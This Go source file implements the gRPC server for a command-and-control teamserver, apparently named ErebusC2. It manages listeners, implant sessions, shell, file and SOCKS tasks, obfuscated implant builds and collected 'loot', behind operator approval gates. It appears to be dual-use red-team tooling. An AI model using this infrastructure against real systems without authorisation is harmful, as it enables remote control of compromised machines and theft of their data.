package server

import (
	"context"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"strings"

	pb "github.com/KKingZero/ARK/pkg/pb"
	"github.com/KKingZero/ARK/server/approval"
	"github.com/KKingZero/ARK/server/builder"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/proto"
)

// resolveProjectRoot finds the ARK repo root (directory containing go.mod).
func resolveProjectRoot() string {
	if v := os.Getenv("ARK_ROOT"); v != "" {
		if _, err := os.Stat(filepath.Join(v, "go.mod")); err == nil {
			return v
		}
	}
	candidates := []string{"."}
	if exe, err := os.Executable(); err == nil {
		candidates = append(candidates, filepath.Dir(exe))
	}
	if wd, err := os.Getwd(); err == nil {
		candidates = append(candidates, wd)
	}
	for _, start := range candidates {
		dir, err := filepath.Abs(start)
		if err != nil {
			continue
		}
		for i := 0; i < 8; i++ {
			if _, err := os.Stat(filepath.Join(dir, "go.mod")); err == nil {
				// Prefer roots that look like ARK (cmd/implant exists).
				if _, err := os.Stat(filepath.Join(dir, "cmd", "implant")); err == nil {
					return dir
				}
			}
			parent := filepath.Dir(dir)
			if parent == dir {
				break
			}
			dir = parent
		}
	}
	return "."
}

// operatorFromContext extracts the operator identity from the mTLS client certificate.
func operatorFromContext(ctx context.Context) string {
	cn, _ := clientIdentityFromContext(ctx)
	return cn
}

// GRPCService implements the ErebusC2 gRPC service.
type GRPCService struct {
	pb.UnimplementedErebusC2Server
	ts *Teamserver
}

func NewGRPCService(ts *Teamserver) *GRPCService {
	return &GRPCService{ts: ts}
}

// --- Listeners ---

func (s *GRPCService) StartListener(ctx context.Context, req *pb.StartListenerRequest) (*pb.StartListenerResponse, error) {
	op := operatorFromContext(ctx)
	log.Printf("[audit] op=StartListener operator=%q name=%q", op, req.GetConfig().GetName())
	if req.Config == nil {
		return &pb.StartListenerResponse{Success: false, Error: "config required"}, nil
	}

	l, err := s.ts.CreateListener(req.Config)
	if err != nil {
		return &pb.StartListenerResponse{Success: false, Error: err.Error()}, nil
	}

	return &pb.StartListenerResponse{
		Success: true,
		Status:  l.Status(),
	}, nil
}

func (s *GRPCService) StopListener(ctx context.Context, req *pb.StopListenerRequest) (*pb.StopListenerResponse, error) {
	op := operatorFromContext(ctx)
	log.Printf("[audit] op=StopListener operator=%q id=%q", op, req.GetId())
	if err := s.ts.Listeners.Stop(req.Id); err != nil {
		return &pb.StopListenerResponse{Success: false, Error: err.Error()}, nil
	}
	return &pb.StopListenerResponse{Success: true}, nil
}

func (s *GRPCService) ListListeners(ctx context.Context, req *pb.ListListenersRequest) (*pb.ListListenersResponse, error) {
	return &pb.ListListenersResponse{Listeners: s.ts.Listeners.List()}, nil
}

// --- Sessions ---

func (s *GRPCService) ListSessions(ctx context.Context, req *pb.ListSessionsRequest) (*pb.ListSessionsResponse, error) {
	sessions := s.ts.Sessions.List()
	var infos []*pb.SessionInfo
	for _, sess := range sessions {
		infos = append(infos, sess.ToProto())
	}
	return &pb.ListSessionsResponse{Sessions: infos}, nil
}

func (s *GRPCService) GetSession(ctx context.Context, req *pb.GetSessionRequest) (*pb.GetSessionResponse, error) {
	sess, ok := s.ts.Sessions.Get(req.SessionId)
	if !ok {
		return nil, status.Errorf(codes.NotFound, "session not found: %s", req.SessionId)
	}
	return &pb.GetSessionResponse{Session: sess.ToProto()}, nil
}

func (s *GRPCService) KillSession(ctx context.Context, req *pb.KillSessionRequest) (*pb.KillSessionResponse, error) {
	op := operatorFromContext(ctx)
	log.Printf("[audit] op=KillSession operator=%q session=%q", op, req.GetSessionId())
	// Enqueue EXIT task so implant terminates on next beacon
	s.ts.Dispatcher.Dispatch(ctx, req.SessionId, pb.TaskType_TASK_EXIT, nil, 0, false)

	if err := s.ts.Sessions.Kill(req.SessionId); err != nil {
		return &pb.KillSessionResponse{Success: false, Error: err.Error()}, nil
	}
	return &pb.KillSessionResponse{Success: true}, nil
}

// --- Tasks ---

// approvalText is what the approver reads. It names the task type, the session,
// and a one-line subject (the shell command or the remote path). File bytes stay out.
func approvalText(taskType pb.TaskType, sessionID string, data []byte) string {
	base := fmt.Sprintf("%s on session %s", taskType.String(), sessionID)
	if subject := approvalSubject(taskType, data); subject != "" {
		return base + ": " + subject
	}
	return base
}

func approvalSubject(taskType pb.TaskType, data []byte) string {
	switch taskType {
	case pb.TaskType_TASK_SHELL:
		task := &pb.ShellTask{}
		if proto.Unmarshal(data, task) != nil {
			return ""
		}
		line := task.Command
		if len(task.Args) > 0 {
			line = strings.TrimSpace(line + " " + strings.Join(task.Args, " "))
		}
		return oneLine(line, 200)
	case pb.TaskType_TASK_FILE_UPLOAD:
		task := &pb.FileUploadTask{}
		if proto.Unmarshal(data, task) != nil {
			return ""
		}
		return fmt.Sprintf("upload %s (%d bytes)", oneLine(task.RemotePath, 200), len(task.Data))
	case pb.TaskType_TASK_FILE_DOWNLOAD:
		task := &pb.FileDownloadTask{}
		if proto.Unmarshal(data, task) != nil {
			return ""
		}
		return "download " + oneLine(task.RemotePath, 200)
	default:
		return ""
	}
}

func oneLine(s string, n int) string {
	s = strings.TrimSpace(strings.ReplaceAll(strings.ReplaceAll(s, "\r", " "), "\n", " "))
	if n > 0 && len(s) > n {
		return s[:n] + "…"
	}
	return s
}

func (s *GRPCService) checkTaskApproval(ctx context.Context, sessionID string, taskType pb.TaskType, data []byte) error {
	need := approval.CheckTaskApproval(s.ts.Approval, taskType, data)
	if !need.Needed {
		return nil
	}
	requester := operatorFromContext(ctx)
	if requester == "" {
		return status.Errorf(codes.PermissionDenied, "operator identity required for high-risk tasks")
	}
	if need.ModuleName != "" {
		desc := fmt.Sprintf("module %s on session %s", need.ModuleName, sessionID)
		approved, err := s.ts.Approval.RequestModuleApproval(ctx, sessionID, need.ModuleName, desc, requester)
		if err != nil {
			return err
		}
		if !approved {
			return status.Errorf(codes.PermissionDenied, "task denied by operator")
		}
		return nil
	}
	desc := approvalText(taskType, sessionID, data)
	approved, err := s.ts.Approval.RequestApproval(ctx, sessionID, taskType, desc, requester)
	if err != nil {
		return err
	}
	if !approved {
		return status.Errorf(codes.PermissionDenied, "task denied by operator")
	}
	return nil
}

func (s *GRPCService) ExecuteTask(ctx context.Context, req *pb.ExecuteTaskRequest) (*pb.ExecuteTaskResponse, error) {
	op := operatorFromContext(ctx)
	log.Printf("[audit] op=ExecuteTask operator=%q session=%q type=%s", op, req.GetSessionId(), req.GetTaskType().String())
	if err := s.checkTaskApproval(ctx, req.SessionId, req.TaskType, req.Data); err != nil {
		return nil, err
	}

	// Reverse SOCKS: start/stop teamserver-side listener bound to the session.
	if s.ts.Socks != nil {
		switch req.TaskType {
		case pb.TaskType_TASK_SOCKS_START:
			port, err := socksListenPort(req.Data)
			if err != nil {
				return nil, status.Errorf(codes.InvalidArgument, "socks start: %v", err)
			}
			if _, err := s.ts.Socks.StartForSession(req.SessionId, port); err != nil {
				return nil, status.Errorf(codes.Internal, "start socks: %v", err)
			}
		case pb.TaskType_TASK_SOCKS_STOP:
			_ = s.ts.Socks.StopForSession(req.SessionId)
		}
	}

	taskID, result, err := s.ts.Dispatcher.Dispatch(ctx, req.SessionId, req.TaskType, req.Data, req.TimeoutMs, req.Wait)
	if err != nil {
		return nil, err
	}
	return &pb.ExecuteTaskResponse{
		TaskId: taskID,
		Result: result,
	}, nil
}

func (s *GRPCService) GetTaskResult(ctx context.Context, req *pb.GetTaskResultRequest) (*pb.GetTaskResultResponse, error) {
	result, pending, err := s.ts.Dispatcher.GetResult(req.TaskId)
	if err != nil {
		return nil, err
	}
	return &pb.GetTaskResultResponse{
		Result:  result,
		Pending: pending,
	}, nil
}

func (s *GRPCService) ListTasks(ctx context.Context, req *pb.ListTasksRequest) (*pb.ListTasksResponse, error) {
	rows, err := s.ts.Store.ListTasksBySession(req.SessionId)
	if err != nil {
		return nil, err
	}

	// Resolve the real implant ID from the session
	implantID := req.SessionId // fallback
	if sess, ok := s.ts.Sessions.Get(req.SessionId); ok {
		implantID = sess.ImplantID
	} else if row, err := s.ts.Store.GetSession(req.SessionId); err == nil {
		implantID = row.ImplantID
	}

	var tasks []*pb.Task
	for _, row := range rows {
		tasks = append(tasks, &pb.Task{
			TaskId:    row.TaskID,
			ImplantId: implantID,
			TaskType:  pb.TaskType(row.TaskType),
			Data:      row.Data,
			TimeoutMs: row.TimeoutMs,
		})
	}
	return &pb.ListTasksResponse{Tasks: tasks}, nil
}

// --- Events ---

func (s *GRPCService) Subscribe(req *pb.SubscribeRequest, stream pb.ErebusC2_SubscribeServer) error {
	ch, unsub := s.ts.Events.Subscribe()
	defer unsub()

	log.Printf("[grpc] new event subscriber")

	for {
		select {
		case event, ok := <-ch:
			if !ok {
				return nil
			}
			if err := stream.Send(event); err != nil {
				return err
			}
		case <-stream.Context().Done():
			return stream.Context().Err()
		}
	}
}

// --- Builder ---

func (s *GRPCService) GenerateImplant(ctx context.Context, req *pb.GenerateImplantRequest) (*pb.GenerateImplantResponse, error) {
	// Resolve ProjectRoot: ARK_ROOT, then walk up from cwd / executable for go.mod.
	projectRoot := resolveProjectRoot()

	// H11: Extract operator identity from mTLS context
	operator := operatorFromContext(ctx)

	buildReq := &builder.BuildRequest{
		Language:  req.Language,
		OS:        req.Os,
		Arch:      req.Arch,
		Transport: req.Transport,
		Callbacks: req.Callbacks,
		SleepMs:   req.SleepMs,
		JitterPct: req.JitterPct,
		Garble:    req.Garble,
		CDNDomain: req.CdnDomain,
		DNSDomain: req.DnsDomain,
		DNSServer: req.DnsServer,
		Format:    builder.Format(req.Format),
		Operator:  operator,
		// Unique per-implant secret is generated inside Build; do not inject fleet PSK.
		ProjectRoot: projectRoot,
	}
	if err := builder.NormalizeBuildRequest(buildReq); err != nil {
		return &pb.GenerateImplantResponse{
			Success: false,
			Error:   err.Error(),
		}, nil
	}

	log.Printf("[audit] op=GenerateImplant operator=%q os=%s arch=%s transport=%s lang=%s",
		operator, buildReq.OS, buildReq.Arch, buildReq.Transport, buildReq.Language)

	// Always embed teamserver CA for HTTPS so implants never fall back to InsecureSkipVerify.
	// DNS transport does not use TLS to the teamserver listener.
	if buildReq.Transport == "https" {
		caPath := filepath.Join(s.ts.Config.DataDir, "ca-cert.pem")
		if _, err := os.Stat(caPath); err != nil {
			return &pb.GenerateImplantResponse{
				Success: false,
				Error:   fmt.Sprintf("teamserver CA required for HTTPS implant builds: %v", err),
			}, nil
		}
		buildReq.CACertPath = caPath
	}

	result, err := builder.Build(buildReq)
	if err != nil {
		return &pb.GenerateImplantResponse{
			Success: false,
			Error:   err.Error(),
		}, nil
	}

	// Persist sealed per-implant secret for auth / session-key wrap.
	if s.ts.Store != nil && result.ImplantID != "" && result.ImplantSecret != "" {
		if err := s.ts.RegisterImplantSecret(result.ImplantID, result.BuildID, operator, result.ImplantSecret, false); err != nil {
			log.Printf("[grpc] warning: failed to register implant secret: %v", err)
			return &pb.GenerateImplantResponse{
				Success: false,
				Error:   fmt.Sprintf("build ok but failed to register implant secret: %v", err),
			}, nil
		}
	}

	// H5: Log warning if build recording fails
	if s.ts.Store != nil {
		if err := builder.RecordBuild(s.ts.Store, buildReq, result); err != nil {
			log.Printf("[grpc] warning: failed to record build: %v", err)
		}
	}

	return &pb.GenerateImplantResponse{
		Success:  true,
		BuildId:  result.BuildID,
		Binary:   result.Binary,
		Filename: result.Filename,
		Format:   string(result.Format),
	}, nil
}

// RegisterImplantSecret stores a sealed per-implant PSK for manual/ldflags builds.
func (s *GRPCService) RegisterImplantSecret(ctx context.Context, req *pb.RegisterImplantSecretRequest) (*pb.RegisterImplantSecretResponse, error) {
	op := operatorFromContext(ctx)
	log.Printf("[audit] op=RegisterImplantSecret operator=%q implant_id=%q", op, req.GetImplantId())
	if req.GetImplantId() == "" || req.GetSecretHex() == "" {
		return &pb.RegisterImplantSecretResponse{
			Success: false,
			Error:   "implant_id and secret_hex required",
		}, nil
	}
	if op == "" {
		return &pb.RegisterImplantSecretResponse{
			Success: false,
			Error:   "operator identity required",
		}, nil
	}
	buildID := req.GetBuildId()
	if buildID == "" {
		buildID = "manual"
	}
	if err := s.ts.RegisterImplantSecret(req.ImplantId, buildID, op, req.SecretHex, true); err != nil {
		return &pb.RegisterImplantSecretResponse{Success: false, Error: err.Error()}, nil
	}
	return &pb.RegisterImplantSecretResponse{Success: true}, nil
}

// ClearReplay drops HMAC replay-cache entries so a surviving implant copy can beacon.
func (s *GRPCService) ClearReplay(ctx context.Context, req *pb.ClearReplayRequest) (*pb.ClearReplayResponse, error) {
	id := req.GetImplantId()
	if id == "" {
		return &pb.ClearReplayResponse{Success: false, Error: "implant_id required"}, nil
	}
	n := 0
	if s.ts != nil && s.ts.replayCache != nil {
		n = s.ts.replayCache.Clear(id)
	}
	log.Printf("[audit] op=ClearReplay implant_id=%q cleared=%d", id, n)
	return &pb.ClearReplayResponse{Success: true, Cleared: int32(n)}, nil
}

// --- Loot ---

func (s *GRPCService) ListLoot(ctx context.Context, req *pb.ListLootRequest) (*pb.ListLootResponse, error) {
	rows, err := s.ts.Store.ListLoot(req.SessionId)
	if err != nil {
		return nil, err
	}
	var items []*pb.LootItem
	for _, row := range rows {
		items = append(items, &pb.LootItem{
			Id:        row.ID,
			Type:      row.Type,
			Source:    row.Source,
			SessionId: row.SessionID,
			Data:      row.Data,
			CreatedAt: row.CreatedAt.Unix(),
		})
	}
	return &pb.ListLootResponse{Items: items}, nil
}

func (s *GRPCService) GetLoot(ctx context.Context, req *pb.GetLootRequest) (*pb.GetLootResponse, error) {
	row, err := s.ts.Store.GetLoot(req.Id)
	if err != nil {
		return nil, err
	}
	return &pb.GetLootResponse{
		Item: &pb.LootItem{
			Id:        row.ID,
			Type:      row.Type,
			Source:    row.Source,
			SessionId: row.SessionID,
			Data:      row.Data,
			CreatedAt: row.CreatedAt.Unix(),
		},
	}, nil
}

// --- Approval Gates ---

func (s *GRPCService) ListPendingApprovals(ctx context.Context, req *pb.ListPendingApprovalsRequest) (*pb.ListPendingApprovalsResponse, error) {
	return &pb.ListPendingApprovalsResponse{
		Approvals: s.ts.Approval.ListPending(),
	}, nil
}

func (s *GRPCService) Approve(ctx context.Context, req *pb.ApproveRequest) (*pb.ApproveResponse, error) {
	approver := operatorFromContext(ctx)
	log.Printf("[audit] op=Approve operator=%q approval_id=%q", approver, req.GetApprovalId())
	if err := s.ts.Approval.Approve(req.ApprovalId, approver); err != nil {
		return &pb.ApproveResponse{Success: false}, err
	}
	return &pb.ApproveResponse{Success: true}, nil
}

func (s *GRPCService) Deny(ctx context.Context, req *pb.DenyRequest) (*pb.DenyResponse, error) {
	denier := operatorFromContext(ctx)
	log.Printf("[audit] op=Deny operator=%q approval_id=%q reason=%q", denier, req.GetApprovalId(), req.GetReason())
	if err := s.ts.Approval.Deny(req.ApprovalId, denier, req.Reason); err != nil {
		return &pb.DenyResponse{Success: false}, err
	}
	return &pb.DenyResponse{Success: true}, nil
}

func (s *GRPCService) RequestHostApproval(ctx context.Context, req *pb.HostApprovalRequest) (*pb.HostApprovalResponse, error) {
	op := strings.TrimSpace(req.GetOpName())
	if op == "" {
		return &pb.HostApprovalResponse{Error: "op_name required"}, nil
	}
	requester := operatorFromContext(ctx)
	log.Printf("[audit] op=RequestHostApproval operator=%q host_op=%q risk=%q", requester, op, req.GetRiskLevel())
	ok, err := s.ts.Approval.RequestHostApproval(ctx, op, req.GetDescription(), req.GetRiskLevel(), requester)
	if err != nil {
		return &pb.HostApprovalResponse{Approved: false, Error: err.Error()}, nil
	}
	if !ok {
		return &pb.HostApprovalResponse{Approved: false, Error: "denied"}, nil
	}
	return &pb.HostApprovalResponse{Approved: true}, nil
}
